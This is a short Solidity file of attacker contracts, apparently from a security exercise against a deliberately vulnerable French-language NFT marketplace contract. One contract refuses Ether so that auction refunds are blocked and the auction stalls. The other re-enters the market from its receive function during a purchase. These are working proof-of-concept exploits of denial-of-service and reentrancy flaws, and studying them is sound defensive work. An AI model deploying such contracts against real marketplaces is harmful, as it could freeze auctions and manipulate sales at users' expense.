// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {ArtToken} from "./ArtToken_vulnerable.sol";

// No receive() function: this contract REFUSES Ether
contract Attaquant {
    ArtToken market;

    constructor(ArtToken _market) {
        market = _market;
    }

    // F8
    function bloquerEnchere(uint id) external payable {
        market.placerOffre{value: msg.value}(id);
    }

    // F9
    function piegerEnchere() external {
        uint id = market.creerOeuvre("piege", 10);
        market.lancerEnchere(id, 0, 1);
    }
}
// F12: tries to call the market again while receiving money
contract AttaquantReentrance {
    ArtToken market;

    constructor(ArtToken _market) {
        market = _market;
    }

    function acheter() external payable {
        market.acheterOeuvre{value: msg.value}(1);
    }

    receive() external payable {
        market.mettreEnVente(1, 1);
    }
}